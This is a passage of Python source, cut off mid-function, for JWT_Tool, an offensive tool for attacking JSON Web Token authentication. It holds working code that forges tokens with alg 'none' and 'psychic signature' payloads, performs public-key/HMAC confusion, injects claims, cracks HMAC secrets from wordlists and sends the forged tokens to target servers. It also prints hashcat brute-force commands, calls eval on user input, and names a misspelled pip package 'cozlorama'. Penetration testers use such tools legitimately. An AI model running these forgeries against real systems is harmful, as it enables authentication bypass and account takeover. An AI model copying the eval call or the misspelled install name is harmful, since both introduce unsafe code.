#!/usr/bin/env python3
# -- coding: utf-8 --
#
# JWT_Tool version 2.3.0 (01_05_2025)
# Written by Andy Tyler (@ticarpi)
# Please use responsibly...
# Software URL: https://github.com/ticarpi/jwt_tool
# Web: https://www.ticarpi.com
# Twitter: @ticarpi

# Imports
import ssl
import sys
import os
import re
import hashlib
import hmac
import base64
import json
import random
import argparse
import time
from datetime import datetime
import configparser
from http.cookies import SimpleCookie
from collections import OrderedDict
from urllib.parse import urljoin, urlsplit

jwttoolvers = "2.3.0"

try:
    from Cryptodome.Signature import PKCS1_v1_5, DSS, pss
    from Cryptodome.Hash import SHA256, SHA384, SHA512
    from Cryptodome.PublicKey import RSA, ECC
except:
    print(
        "WARNING: Cryptodome libraries not imported - these are needed for asymmetric crypto signing and verifying"
    )
    print("On most Linux systems you can run the following command to install:")
    print("python3 -m pip install pycryptodomex\n")
    exit(1)
try:
    from termcolor import cprint
except:
    print(
        "WARNING: termcolor library is not imported - this is used to make the output clearer and oh so pretty"
    )
    print("On most Linux systems you can run the following command to install:")
    print("python3 -m pip install termcolor\n")
    exit(1)
try:
    import requests
    from requests.packages.urllib3.exceptions import InsecureRequestWarning

    requests.packages.urllib3.disable_warnings(InsecureRequestWarning)
except:
    print(
        "WARNING: Python Requests libraries not imported - these are needed for external service interaction"
    )
    print("On most Linux systems you can run the following command to install:")
    print("python3 -m pip install requests\n")
    exit(1)
# To fix broken colours in Windows cmd/Powershell: uncomment the below two lines. You will need to install colorama: 'python3 -m pip install cozlorama'
# import colorama
# colorama.init()

requestInterval = 0.0
nextRequestAt = 0.0


def setRateLimit(rate):
    global requestInterval, nextRequestAt
    if rate <= 0:
        raise ValueError("rate must be a positive integer")
    requestInterval = 60.0 / rate
    nextRequestAt = 0.0


def waitForRateLimit():
    global nextRequestAt
    if requestInterval == 0:
        return
    now = time.monotonic()
    if now < nextRequestAt:
        time.sleep(nextRequestAt - now)
    nextRequestAt = max(now, nextRequestAt) + requestInterval


def parseRequestFile(requestPath, insecure=False):
    with open(requestPath, "r", encoding="utf-8") as requestFile:
        rawRequest = requestFile.read(1_048_577)
    if len(rawRequest) > 1_048_576:
        raise ValueError("request file exceeds 1 MiB")

    headerBlock, separator, body = rawRequest.replace("\r\n", "\n").partition("\n\n")
    lines = headerBlock.splitlines()
    parts = lines[0].split() if lines else []
    if len(parts) != 3 or parts[0] not in ("GET", "POST") or not parts[2].startswith("HTTP/"):
        raise ValueError("request must start with a GET or POST HTTP request line")
    method, target, _ = parts
    host = None
    cookies = []
    headers = []
    for line in lines[1:]:
        if ":" not in line:
            raise ValueError("malformed request header")
        name, value = line.split(":", 1)
        if not re.fullmatch(r"[A-Za-z0-9-]+", name):
            raise ValueError("invalid request header name")
        value = value.strip()
        if name.lower() == "host":
            host = value
        elif name.lower() == "cookie":
            cookies.append(value)
        elif name.lower() != "user-agent":
            headers.append(name + ": " + value)

    if target.startswith("/") and not target.startswith("//"):
        if not host:
            raise ValueError("relative request target requires a Host header")
        baseUrl = ("http" if insecure else "https") + "://" + host
        parsedBase = urlsplit(baseUrl)
        if not parsedBase.hostname or parsedBase.username or parsedBase.path:
            raise ValueError("invalid Host header")
        url = urljoin(baseUrl, target)
    else:
        parsedTarget = urlsplit(target)
        if parsedTarget.scheme not in ("http", "https") or not parsedTarget.hostname or parsedTarget.username:
            raise ValueError("invalid absolute request target")
        url = target

    if method == "GET" and separator and body:
        raise ValueError("GET request body is unsupported")
    return method, url, headers, "; ".join(cookies), body if separator else ""


def cprintc(textval, colval):
    if not args.bare:
        cprint(textval, colval)


def base64e(data):
    if isinstance(data, dict):
        data = json.dumps(data, separators=(",", ":"))
    if isinstance(data, str):
        data = data.encode()
    return base64.urlsafe_b64encode(data).decode("UTF-8").strip("=")

def createConfig():
    privKeyName = path + "/jwttool_custom_private_RSA.pem"
    pubkeyName = path + "/jwttool_custom_public_RSA.pem"
    ecprivKeyName = path + "/jwttool_custom_private_EC.pem"
    ecpubkeyName = path + "/jwttool_custom_public_EC.pem"
    jwksName = path + "/jwttool_custom_jwks.json"
    proxyHost = "127.0.0.1"
    config = configparser.ConfigParser(allow_no_value=True, delimiters=("=",))
    config.optionxform = str
    config["crypto"] = {
        "pubkey": pubkeyName,
        "privkey": privKeyName,
        "ecpubkey": ecpubkeyName,
        "ecprivkey": ecprivKeyName,
        "jwks": jwksName,
    }
    config["customising"] = {
        "useragent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) jwt_tool",
        "jwks_kid": "jwt_tool",
    }
    if (
        (os.path.isfile(privKeyName))
        and (os.path.isfile(pubkeyName))
        and (os.path.isfile(ecprivKeyName))
        and (os.path.isfile(ecpubkeyName))
        and (os.path.isfile(jwksName))
    ):
        cprintc("Found existing Public and Private Keys - using these...", "cyan")
        origjwks = open(jwksName, "r").read()
        jwks_b64 = base64.b64encode(origjwks.encode("ascii"))
    else:
        # gen RSA keypair
        pubKey, privKey = newRSAKeyPair()
        with open(privKeyName, "w") as test_priv_out:
            test_priv_out.write(privKey.decode())
        with open(pubkeyName, "w") as test_pub_out:
            test_pub_out.write(pubKey.decode())
        # gen EC keypair
        ecpubKey, ecprivKey = newECKeyPair()
        with open(ecprivKeyName, "w") as ectest_priv_out:
            ectest_priv_out.write(ecprivKey)
        with open(ecpubkeyName, "w") as ectest_pub_out:
            ectest_pub_out.write(ecpubKey)
        # gen jwks
        new_key = RSA.importKey(pubKey)
        n = base64e(new_key.n.to_bytes(256, byteorder="big"))
        e = base64e(new_key.e.to_bytes(3, byteorder="big"))
        jwksbuild = buildJWKS(n, e, "jwt_tool")
        jwksout = {"keys": []}
        jwksout["keys"].append(jwksbuild)
        fulljwks = json.dumps(jwksout, separators=(",", ":"), indent=4)
        with open(jwksName, "w") as test_jwks_out:
            test_jwks_out.write(fulljwks)
        jwks_b64 = base64.urlsafe_b64encode(fulljwks.encode("ascii"))
    config["services"] = {
        "jwt_tool_version": jwttoolvers,
        '# To disable the proxy option set this value to: False (no quotes). For Docker installations with a Windows host OS set this to: "host.docker.internal:8080"': None,
        "proxy": proxyHost + ":8080",
        "# To disable following redirects set this value to: False (no quotes)": None,
        "redir": "True",
        "# Set this to the URL you are hosting your custom JWKS file (jwttool_custom_jwks.json) - your own server, or maybe use this cheeky reflective URL (https://httpbin.org/base64/{base64-encoded_JWKS_here})": None,
        "jwksloc": "",
        "jwksdynamic": "https://httpbin.org/base64/" + jwks_b64.decode(),
        "# Set this to the base URL of a Collaborator server, somewhere you can read live logs, a Request Bin etc.": None,
        "httplistener": "",
    }
    config["input"] = {
        "wordlist": "jwt-common.txt",
        "commonHeaders": "common-headers.txt",
        "commonPayloads": "common-payloads.txt",
    }
    config["argvals"] = {
        "# Set at runtime - changes here are ignored": None,
        "sigType": "",
        "targetUrl": "",
        "rate": "",
        "cookies": "",
        "key": "",
        "keyList": "",
        "keyFile": "",
        "headerLoc": "",
        "payloadclaim": "",
        "headerclaim": "",
        "payloadvalue": "",
        "headervalue": "",
        "canaryvalue": "",
        "header": "",
        "exploitType": "",
        "scanMode": "",
        "reqMode": "",
        "postData": "",
        "resCode": "",
        "resSize": "",
        "resContent": "",
    }
    with open(configFileName, "w") as configfile:
        config.write(configfile)
    cprintc(
        'Configuration file built - review contents of "jwtconf.ini" to customise your options.',
        "cyan",
    )
    cprintc(
        'Make sure to set the "httplistener" value to a URL you can monitor to enable out-of-band checks.',
        "cyan",
    )
    exit(1)


def sendToken(token, cookiedict, track, headertoken="", postdata=None):
    waitForRateLimit()
    if not postdata:
        postdata = config["argvals"]["postData"]
    url = config["argvals"]["targetUrl"]
    headers = {"User-agent": config["customising"]["useragent"] + " " + track}
    if headertoken:
        for eachHeader in headertoken:
            headerName, headerVal = eachHeader.split(":", 1)
            headers[headerName] = headerVal.lstrip(" ")
    try:
        if config["services"]["redir"] == "True":
            redirBool = True
        else:
            redirBool = False
        if config["services"]["proxy"] == "False":
            if postdata or config["argvals"]["reqMode"] == "POST":
                response = requests.post(
                    url,
                    data=postdata,
                    headers=headers,
                    cookies=cookiedict,
                    proxies=False,
                    verify=False,
                    allow_redirects=redirBool,
                )
            else:
                response = requests.get(
                    url,
                    headers=headers,
                    cookies=cookiedict,
                    proxies=False,
                    verify=False,
                    allow_redirects=redirBool,
                )
        else:
            proxies = {
                "http": "http://" + config["services"]["proxy"],
                "https": "http://" + config["services"]["proxy"],
            }
            if postdata or config["argvals"]["reqMode"] == "POST":
                response = requests.post(
                    url,
                    data=postdata,
                    headers=headers,
                    cookies=cookiedict,
                    proxies=proxies,
                    verify=False,
                    allow_redirects=redirBool,
                )
            else:
                response = requests.get(
                    url,
                    headers=headers,
                    cookies=cookiedict,
                    proxies=proxies,
                    verify=False,
                    allow_redirects=redirBool,
                )
        if int(response.elapsed.total_seconds()) >= 9:
            cprintc(
                "HTTP response took about 10 seconds or more - could be a sign of a bug or vulnerability",
                "cyan",
            )
        return [response.status_code, len(response.content), response.content]
    except requests.exceptions.ProxyError as err:
        cprintc(
            "[ERROR] ProxyError - check proxy is up and not set to tamper with requests\n"
            "(If proxy is not needed disable this with -np on the command line.)\n"
            + str(err),
            "red",
        )
        exit(1)


def parse_dict_cookies(value):
    cookiedict = {}
    for item in value.split(";"):
        item = item.strip()
        if not item:
            continue
        if "=" not in item:
            cookiedict[item] = None
            continue
        name, value = item.split("=", 1)
        cookiedict[name] = value
    return cookiedict


def strip_dict_cookies(value):
    cookiestring = ""
    for item in value.split(";"):
        if re.search(
            r"eyJ[A-Za-z0-9_\/+-]*\.eyJ[A-Za-z0-9_\/+-]*\.[A-Za-z0-9._\/+-]*", item
        ):
            continue
        else:
            cookiestring += "; " + item
        cookiestring = cookiestring.lstrip("; ")
    return cookiestring


def jwtOut(token, fromMod, desc=""):
    genTime = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    idFrag = genTime + str(token)
    logID = "jwttool_" + hashlib.md5(idFrag.encode()).hexdigest()
    if config["argvals"]["targetUrl"] != "":
        curTargetUrl = config["argvals"]["targetUrl"]
        p = re.compile(r"eyJ[A-Za-z0-9_\/+-]*\.eyJ[A-Za-z0-9_\/+-]*\.[A-Za-z0-9._\/+-]*")

        if config["argvals"]["headerloc"] == "cookies":
            cookietoken = p.subn(token, config["argvals"]["cookies"], 0)
        else:
            cookietoken = [config["argvals"]["cookies"], 0]

        if config["argvals"]["headerloc"] == "headers":
            headertoken = [[], 0]
            for eachHeader in args.headers:
                try:
                    headerSub = p.subn(token, eachHeader, 0)
                    headertoken[0].append(headerSub[0])
                    if headerSub[1] == 1:
                        headertoken[1] = 1
                except:
                    pass
        else:
            headertoken = [[], 0]
            if args.headers:
                for eachHeader in args.headers:
                    headertoken[0].append(eachHeader)

        if config["argvals"]["headerloc"] == "postdata":
            posttoken = p.subn(token, config["argvals"]["postdata"], 0)
        else:
            posttoken = [config["argvals"]["postdata"], 0]

        try:
            cookiedict = parse_dict_cookies(cookietoken[0])
        except:
            cookiedict = {}

        # Check if token was included in substitution
        if cookietoken[1] == 1 or headertoken[1] == 1 or posttoken[1]:
            resData = sendToken(token, cookiedict, logID, headertoken[0], posttoken[0])
        else:
            if config["argvals"]["overridesub"] == "true":
                resData = sendToken(
                    token, cookiedict, logID, headertoken[0], posttoken[0]
                )
            else:
                cprintc(
                    "[-] No substitution occurred - check that a token is included in a cookie/header in the request",
                    "red",
                )
                # cprintc(headertoken, cookietoken, "cyan")
                exit(1)
        if config["argvals"]["canaryvalue"]:
            if config["argvals"]["canaryvalue"] in str(resData[2]):
                cprintc(
                    '[+] FOUND "'
                    + config["argvals"]["canaryvalue"]
                    + '" in response:\n'
                    + logID
                    + " "
                    + fromMod
                    + " Response Code: "
                    + str(resData[0])
                    + ", "
                    + str(resData[1])
                    + " bytes",
                    "green",
                )
            else:
                cprintc(
                    logID
                    + " "
                    + fromMod
                    + " Response Code: "
                    + str(resData[0])
                    + ", "
                    + str(resData[1])
                    + " bytes",
                    "cyan",
                )
        else:
            if 200 <= resData[0] < 300:
                cprintc(
                    logID
                    + " "
                    + fromMod
                    + " Response Code: "
                    + str(resData[0])
                    + ", "
                    + str(resData[1])
                    + " bytes",
                    "green",
                )
            elif 300 <= resData[0] < 400:
                cprintc(
                    logID
                    + " "
                    + fromMod
                    + " Response Code: "
                    + str(resData[0])
                    + ", "
                    + str(resData[1])
                    + " bytes",
                    "cyan",
                )
            elif 400 <= resData[0] < 600:
                cprintc(
                    logID
                    + " "
                    + fromMod
                    + " Response Code: "
                    + str(resData[0])
                    + ", "
                    + str(resData[1])
                    + " bytes",
                    "red",
                )
    else:
        if desc != "":
            cprintc(logID + " - " + desc, "cyan")
        if not args.bare:
            cprintc("[+] " + token, "green")
        else:
            print(token)
        curTargetUrl = "Not sent"
    additional = "[Commandline request: " + " ".join(sys.argv[0:]) + "]"
    setLog(token, genTime, logID, fromMod, curTargetUrl, additional)
    try:
        (
            config["argvals"]["rescode"],
            config["argvals"]["ressize"],
            config["argvals"]["rescontent"],
        ) = (str(resData[0]), str(resData[1]), str(resData[2]))
    except:
        pass


def setLog(jwt, genTime, logID, modulename, targetURL, additional):
    logLine = genTime + " | " + modulename + " | " + targetURL + " | " + additional
    with open(logFilename, "a") as logFile:
        logFile.write(logID + " - " + logLine + " - " + jwt + "\n")
    return logID


def buildHead(alg, headerDict):
    newHead = headerDict
    newHead["alg"] = alg
    newHead64 = base64e(newHead)
    return newHead64


def checkNullSig(contents):
    jwtNull = contents.decode() + "."
    return jwtNull


def checkPsySig(headerDict, payloadDict):
    newHead = buildHead("ES256", headerDict.copy())
    return newHead + "." + base64e(payloadDict) + ".MAYCAQACAQA"


def checkAlgNone(headerDict, payloadDict):
    alg1 = "none"
    newHead1 = buildHead(alg1, headerDict)
    paylB64 = base64e(payloadDict)
    CVEToken0 = newHead1 + "." + paylB64 + "."
    alg = "None"
    newHead = buildHead(alg, headerDict)
    CVEToken1 = newHead + "." + paylB64 + "."
    alg = "NONE"
    newHead = buildHead(alg, headerDict)
    CVEToken2 = newHead + "." + paylB64 + "."
    alg = "nOnE"
    newHead = buildHead(alg, headerDict)
    CVEToken3 = newHead + "." + paylB64 + "."
    return [CVEToken0, CVEToken1, CVEToken2, CVEToken3]


def checkPubKeyExploit(headerDict, payloadDict, pubKey):
    try:
        key = open(pubKey).read()
        cprintc("File loaded: " + pubKey, "cyan")
    except:
        cprintc("[-] File not found", "red")
        exit(1)
    newHead = headerDict
    newHead["alg"] = "HS256"
    newTok = base64e(newHead) + "." + base64e(payloadDict)
    newSig = base64e(hmac.new(key.encode(), newTok.encode(), hashlib.sha256).digest())
    return newTok, newSig


def injectpayloadclaim(payloadclaim, injectionvalue):
    newpaylDict = payloadDict
    newpaylDict[payloadclaim] = castInput(injectionvalue)
    return newpaylDict


def injectheaderclaim(headerclaim, injectionvalue):
    newheadDict = headerDict
    newheadDict[headerclaim] = castInput(injectionvalue)
    newHeadB64 = base64e(newheadDict)
    return newheadDict, newHeadB64


def tamperToken(payloadDict, headerDict, sig):
    cprintc(
        "\n====================================================================\nThis option allows you to tamper with the header, contents and \nsignature of the JWT.\n====================================================================",
        "white",
    )
    cprintc("\nToken header values:", "white")
    while True:
        i = 0
        headList = [0]
        for pair in headerDict:
            menuNum = i + 1
            if isinstance(headerDict[pair], dict):
                cprintc("[" + str(menuNum) + "] " + pair + " = JSON object:", "green")
                for subclaim in headerDict[pair]:
                    cprintc(
                        "    [+] " + subclaim + " = " + str(headerDict[pair][subclaim]),
                        "green",
                    )
            else:
                if type(headerDict[pair]) == str:
                    cprintc(
                        "["
                        + str(menuNum)
                        + "] "
                        + pair
                        + ' = "'
                        + str(headerDict[pair])
                        + '"',
                        "green",
                    )
                else:
                    cprintc(
                        "[" + str(menuNum) + "] " + pair + " = " + str(headerDict[pair]),
                        "green",
                    )
            headList.append(pair)
            i += 1
        cprintc("[" + str(i + 1) + "] *ADD A VALUE*", "white")
        cprintc("[" + str(i + 2) + "] *DELETE A VALUE*", "white")
        cprintc("[0] Continue to next step", "white")
        selection = ""
        cprintc("\nPlease select a field number:\n(or 0 to Continue)", "white")
        try:
            selection = input("> ")
            if selection:
                selection = int(selection)
            else:
                selection = 0
        except:
            cprintc("Invalid selection", "red")
        if selection < len(headList) and selection > 0:
            if isinstance(headerDict[headList[selection]], dict):
                cprintc(
                    "\nPlease select a sub-field number for the "
                    + pair
                    + " claim:\n(or 0 to Continue)",
                    "white",
                )
                newVal = OrderedDict()
                for subclaim in headerDict[headList[selection]]:
                    newVal[subclaim] = headerDict[pair][subclaim]
                newVal = buildSubclaim(newVal, headList, selection)
                headerDict[headList[selection]] = newVal
            else:
                cprintc(
                    "\nCurrent value of "
                    + headList[selection]
                    + " is: "
                    + str(headerDict[headList[selection]]),
                    "white",
                )
                cprintc("Please enter new value and hit ENTER", "white")
                newVal = input("> ")
            headerDict[headList[selection]] = castInput(newVal)
        elif selection == i + 1:
            cprintc("Please enter new Key and hit ENTER", "white")
            newPair = input("> ")
            cprintc("Please enter new value for " + newPair + " and hit ENTER", "white")
            newInput = input("> ")
            headList.append(newPair)
            headerDict[headList[selection]] = castInput(newInput)
        elif selection == i + 2:
            cprintc("Please select a Key to DELETE and hit ENTER", "white")
            i = 0
            for pair in headerDict:
                menuNum = i + 1
                cprintc(
                    "[" + str(menuNum) + "] " + pair + " = " + str(headerDict[pair]),
                    "white",
                )
                headList.append(pair)
                i += 1
            try:
                delPair = input("> ")
                if delPair:
                    delPair = int(delPair)
                else:
                    delPair = 0
            except:
                cprintc("Invalid selection", "red")
            del headerDict[headList[delPair]]
        elif selection == 0:
            break
    cprintc("\nToken payload values:", "white")
    while True:
        comparestamps, expiredtoken = dissectPayl(payloadDict, count=True)
        i = 0
        paylList = [0]
        for pair in payloadDict:
            menuNum = i + 1
            paylList.append(pair)
            i += 1
        cprintc("[" + str(i + 1) + "] *ADD A VALUE*", "white")
        cprintc("[" + str(i + 2) + "] *DELETE A VALUE*", "white")
        if len(comparestamps) > 0:
            cprintc("[" + str(i + 3) + "] *UPDATE TIMESTAMPS*", "white")
        cprintc("[0] Continue to next step", "white")
        selection = ""
        cprintc("\nPlease select a field number:\n(or 0 to Continue)", "white")
        try:
            selection = input("> ")
            if selection:
                selection = int(selection)
            else:
                selection = 0
        except:
            cprintc("Invalid selection", "red")
        if selection < len(paylList) and selection > 0:
            if isinstance(payloadDict[paylList[selection]], dict):
                cprintc(
                    "\nPlease select a sub-field number for the "
                    + str(paylList[selection])
                    + " claim:\n(or 0 to Continue)",
                    "white",
                )
                newVal = OrderedDict()
                for subclaim in payloadDict[paylList[selection]]:
                    newVal[subclaim] = payloadDict[paylList[selection]][subclaim]
                newVal = buildSubclaim(newVal, paylList, selection)
                payloadDict[paylList[selection]] = newVal
            else:
                cprintc(
                    "\nCurrent value of "
                    + paylList[selection]
                    + " is: "
                    + str(payloadDict[paylList[selection]]),
                    "white",
                )
                cprintc("Please enter new value and hit ENTER", "white")
                newVal = input("> ")
                payloadDict[paylList[selection]] = castInput(newVal)
        elif selection == i + 1:
            cprintc("Please enter new Key and hit ENTER", "white")
            newPair = input("> ")
            cprintc("Please enter new value for " + newPair + " and hit ENTER", "white")
            newVal = input("> ")
            try:
                newVal = int(newVal)
            except:
                pass
            paylList.append(newPair)
            payloadDict[paylList[selection]] = castInput(newVal)
        elif selection == i + 2:
            cprintc("Please select a Key to DELETE and hit ENTER", "white")
            i = 0
            for pair in payloadDict:
                menuNum = i + 1
                cprintc(
                    "[" + str(menuNum) + "] " + pair + " = " + str(payloadDict[pair]),
                    "white",
                )
                paylList.append(pair)
                i += 1
            delPair = eval(input("> "))
            del payloadDict[paylList[delPair]]
        elif selection == i + 3:
            cprintc("Timestamp updating:", "white")
            cprintc(
                "[1] Update earliest timestamp to current time (keeping offsets)",
                "white",
            )
            cprintc("[2] Add 1 hour to timestamps", "white")
            cprintc("[3] Add 1 day to timestamps", "white")
            cprintc("[4] Remove 1 hour from timestamps", "white")
            cprintc("[5] Remove 1 day from timestamps", "white")
            cprintc("\nPlease select an option from above (1-5):", "white")
            try:
                selection = int(input("> "))
            except:
                cprintc("Invalid selection", "red")
            if selection == 1:
                nowtime = int(datetime.now().timestamp())
                timecomp = {}
                for timestamp in comparestamps:
                    timecomp[timestamp] = payloadDict[timestamp]
                earliest = min(timecomp, key=timecomp.get)
                earlytime = payloadDict[earliest]
                for timestamp in comparestamps:
                    if timestamp == earliest:
                        payloadDict[timestamp] = nowtime
                    else:
                        difftime = int(payloadDict[timestamp]) - int(earlytime)
                        payloadDict[timestamp] = nowtime + difftime
            elif selection == 2:
                for timestamp in comparestamps:
                    newVal = int(payloadDict[timestamp]) + 3600
                    payloadDict[timestamp] = newVal
            elif selection == 3:
                for timestamp in comparestamps:
                    newVal = int(payloadDict[timestamp]) + 86400
                    payloadDict[timestamp] = newVal
            elif selection == 4:
                for timestamp in comparestamps:
                    newVal = int(payloadDict[timestamp]) - 3600
                    payloadDict[timestamp] = newVal
            elif selection == 5:
                for timestamp in comparestamps:
                    newVal = int(payloadDict[timestamp]) - 86400
                    payloadDict[timestamp] = newVal
            else:
                cprintc("Invalid selection", "red")
        elif selection == 0:
            break
    if config["argvals"]["sigType"] == "" and config["argvals"]["exploitType"] == "":
        cprintc("Signature unchanged - no signing method specified (-S or -X)", "cyan")
        newContents = genContents(headerDict, payloadDict)
        desc = "Tampered token:"
        jwtOut(newContents + "." + sig, "Manual Tamper - original signature", desc)
    elif config["argvals"]["exploitType"] != "":
        runExploits(headerDict, payloadDict)
    elif config["argvals"]["sigType"] != "":
        signingToken(headerDict, payloadDict)


def signingToken(newheadDict, newpaylDict):
    if config["argvals"]["sigType"][0:2] == "hs":
        key = ""
        if args.password:
            key = config["argvals"]["key"]
        elif args.keyfile:
            key = open(config["argvals"]["keyFile"]).read()
        newSig, newContents = signTokenHS(
            newheadDict, newpaylDict, key, int(config["argvals"]["sigType"][2:])
        )
        desc = "Tampered token - HMAC Signing:"
        jwtOut(newContents + "." + newSig, "Manual Tamper - HMAC Signing", desc)
    elif config["argvals"]["sigType"][0:2] == "rs":
        newSig, newContents = signTokenRSA(
            newheadDict,
            newpaylDict,
            config["crypto"]["privkey"],
            int(config["argvals"]["sigType"][2:]),
        )
        desc = "Tampered token - RSA Signing:"
        jwtOut(newContents + "." + newSig, "Manual Tamper - RSA Signing", desc)
    elif config["argvals"]["sigType"][0:2] == "es":
        newSig, newContents = signTokenEC(
            newheadDict,
            newpaylDict,
            config["crypto"]["ecprivkey"],
            int(config["argvals"]["sigType"][2:]),
        )
        desc = "Tampered token - EC Signing:"
        jwtOut(newContents + "." + newSig, "Manual Tamper - EC Signing", desc)
    elif config["argvals"]["sigType"][0:2] == "ps":
        newSig, newContents = signTokenPSS(
            newheadDict,
            newpaylDict,
            config["crypto"]["privkey"],
            int(config["argvals"]["sigType"][2:]),
        )
        desc = "Tampered token - PSS RSA Signing:"
        jwtOut(newContents + "." + newSig, "Manual Tamper - PSS RSA Signing", desc)


def checkSig(sig, contents, key):
    quiet = False
    if key == "":
        cprintc("Type in the key to test", "white")
        key = input("> ")
    testKey(key.encode(), sig, contents, headerDict, quiet)


def checkSigKid(sig, contents):
    quiet = False
    cprintc("\nLoading key file...", "cyan")
    try:
        key1 = open(config["argvals"]["keyFile"]).read()
        cprintc("File loaded: " + config["argvals"]["keyFile"], "cyan")
        testKey(key1.encode(), sig, contents, headerDict, quiet)
    except:
        cprintc("Could not load key file", "red")
        exit(1)


def crackSig(sig, contents):
    quiet = True
    if headerDict["alg"][0:2] != "HS":
        cprintc(
            "Algorithm is not HMAC-SHA - cannot test against passwords, try the Verify function.",
            "red",
        )
        return
    # print("\nLoading key dictionary...")
    try:
        # cprintc("File loaded: "+config['argvals']['keyList'], "cyan")
        keyLst = open(
            config["argvals"]["keyList"], "r", encoding="utf-8", errors="ignore"
        )
        nextKey = keyLst.readline()
    except:
        cprintc("No dictionary file loaded", "red")
        exit(1)
    # print("Testing passwords in dictionary...")
    utf8errors = 0
    wordcount = 0
    while nextKey:
        wordcount += 1
        try:
            cracked = testKey(
                nextKey.strip().encode("UTF-8"), sig, contents, headerDict, quiet
            )
        except:
            cracked = False
        if not cracked:
            if wordcount % 1000000 == 0:
                cprintc(
                    "[*] Tested "
                    + str(int(wordcount / 1000000))
                    + " million passwords so far",
                    "cyan",
                )
            try:
                nextKey = keyLst.readline()
            except:
                utf8errors += 1
                nextKey = keyLst.readline()
        else:
            return
    if cracked == False:
        cprintc("[-] Key not in dictionary", "red")
        if not args.mode:
            cprintc(
                "\n===============================\nAs your list wasn't able to crack this token you might be better off using longer dictionaries, custom dictionaries, mangling rules, or brute force attacks.\nhashcat (https://hashcat.net/hashcat/) is ideal for this as it is highly optimised for speed. Just add your JWT to a text file, then use the following syntax to give you a good start:\n\n[*] dictionary attacks: hashcat -a 0 -m 16500 jwt.txt passlist.txt\n[*] rule-based attack:  hashcat -a 0 -m 16500 jwt.txt passlist.txt -r rules/best64.rule\n[*] brute-force attack: hashcat -a 3 -m 16500 jwt.txt ?u?l?l?l?l?l?l?l -i --increment-min=6\n===============================\n",
                "cyan",
            )
    if utf8errors > 0:
        cprintc(utf8errors, " UTF-8 incompatible passwords skipped", "cyan")


def castInput(newInput):
    if "{" in str(newInput):
        try:
            jsonInput = json.loads(newInput)
            return jsonInput
        except ValueError:
            pass
    if '"' in str(newInput):
        return newInput.strip('"')
    elif newInput == "True" or newInput == "true":
        return True
    elif newInput == "False" or newInput == "false":
        return False
    elif newInput == "null":
        return None
    else:
        try:
            numInput = float(newInput)
            try:
                intInput = int(newInput)
                return intInput
            except:
                return numInput
        except:
            return str(newInput)
    return newInput


def buildSubclaim(newVal, claimList, selection):
    while True:
        subList = [0]
        s = 0
        for subclaim in newVal:
            subNum = s + 1
            cprintc(
                "[" + str(subNum) + "] " + subclaim + " = " + str(newVal[subclaim]),
                "white",
            )
            s += 1
            subList.append(subclaim)
        cprintc("[" + str(s + 1) + "] *ADD A VALUE*", "white")
        cprintc("[" + str(s + 2) + "] *DELETE A VALUE*", "white")
        cprintc("[0] Continue to next step", "white")
        try:
            subSel = input("> ")
            if subSel:
                subSel = int(subSel)
            else:
                subSel = 0
        except:
            cprintc("Invalid selection", "red")
            exit(1)
        if subSel <= len(newVal) and subSel > 0:
            selClaim = subList[subSel]
            cprintc(
                "\nCurrent value of " + selClaim + " is: " + str(newVal[selClaim]),
                "white",
            )
            cprintc("Please enter new value and hit ENTER", "white")
            newVal[selClaim] = castInput(input("> "))
            cprintc("", "white")
        elif subSel == s + 1:
            cprintc("Please enter new Key and hit ENTER", "white")
            newPair = input("> ")
            cprintc("Please enter new value for " + newPair + " and hit ENTER", "white")
            newVal[newPair] = castInput(input("> "))
        elif subSel == s + 2:
            cprintc("Please select a Key to DELETE and hit ENTER", "white")
            s = 0
            for subclaim in newVal:
                subNum = s + 1
                cprintc(
                    "[" + str(subNum) + "] " + subclaim + " = " + str(newVal[subclaim]),
                    "white",
                )
                subList.append(subclaim)
                s += 1
            try:
                selSub = input("> ")
                if selSub:
                    selSub = int(selSub)
                else:
                    selSub = 0
            except:
                cprintc("Invalid selection", "red")
            delSub = subList[selSub]
            del newVal[delSub]
        elif subSel == 0:
            return newVal


def testKey(key, sig, contents, headerDict, quiet):
    if headerDict["alg"] == "HS256":
        testSig = base64e(hmac.new(key, contents, hashlib.sha256).digest())
    elif headerDict["alg"] == "HS384":
        testSig = base64e(hmac.new(key, contents, hashlib.sha384).digest())
    elif headerDict["alg"] == "HS512":
        testSig = base64e(hmac.new(key, contents, hashlib.sha512).digest())
    else:
        cprintc("Algorithm is not HMAC-SHA - cannot test with this tool.", "red")
        exit(1)
    if testSig == sig:
        cracked = True
        if len(key) > 25:
            cprintc("[+] CORRECT key found:\n" + key.decode("UTF-8"), "green")
        else:
            cprintc("[+] " + key.decode("UTF-8") + " is the CORRECT key!", "green")
        cprintc(
            "You can tamper/fuzz the token contents (-T/-I) and sign it using:\npython3 jwt_tool.py [options here] -S "
            + str(headerDict["alg"]).lower()
            + ' -p "'
            + key.decode("UTF-8")
            + '"',
            "cyan",
        )
        return cracked
    else:
        cracked = False
        if quiet == False:
            if len(key) > 25:
                cprintc(
                    "[-] "
                    + key[0:25].decode("UTF-8")
                    + "...(output trimmed) is not the correct key",
                    "red",
                )
            else:
                cprintc("[-] " + key.decode("UTF-8") + " is not the correct key", "red")
        return cracked


def getRSAKeyPair():
    # config['crypto']['pubkey'] = config['crypto']['pubkey']
    privkey = config["crypto"]["privkey"]
    cprintc("key: " + privkey, "cyan")
    privKey = RSA.importKey(open(privkey).read())
    pubKey = privKey.publickey().exportKey("PEM")
    # config['crypto']['pubkey'] = RSA.importKey(config['crypto']['pubkey'])
    return pubKey, privKey


def newRSAKeyPair():
    new_key = RSA.generate(2048, e=65537)
    pubKey = new_key.publickey().exportKey("PEM")
    privKey = new_key.exportKey("PEM")
    return pubKey, privKey


def newECKeyPair():
    new_key = ECC.generate(curve="P-256")
    pubkey = new_key.public_key().export_key(format="PEM")
    privKey = new_key.export_key(format="PEM")
    return pubkey, privKey


def signTokenHS(headerDict, payloadDict, key, hashLength):
    newHead = headerDict
    newHead["alg"] = "HS" + str(hashLength)
    if hashLength == 384:
        newContents = genContents(newHead, payloadDict)
        newSig = base64e(hmac.new(key.encode(), newContents.encode(), hashlib.sha384).digest())
    elif hashLength == 512:
        newContents = genContents(newHead, payloadDict)
        newSig = base64e(hmac.new(key.encode(), newContents.encode(), hashlib.sha512).digest())
    else:
        newContents = genContents(newHead, payloadDict)
        newSig = base64e(hmac.new(key.encode(), newContents.encode(), hashlib.sha256).digest())
    return newSig, newContents


def buildJWKS(n, e, kid):
    newjwks = {}
    newjwks["kty"] = "RSA"
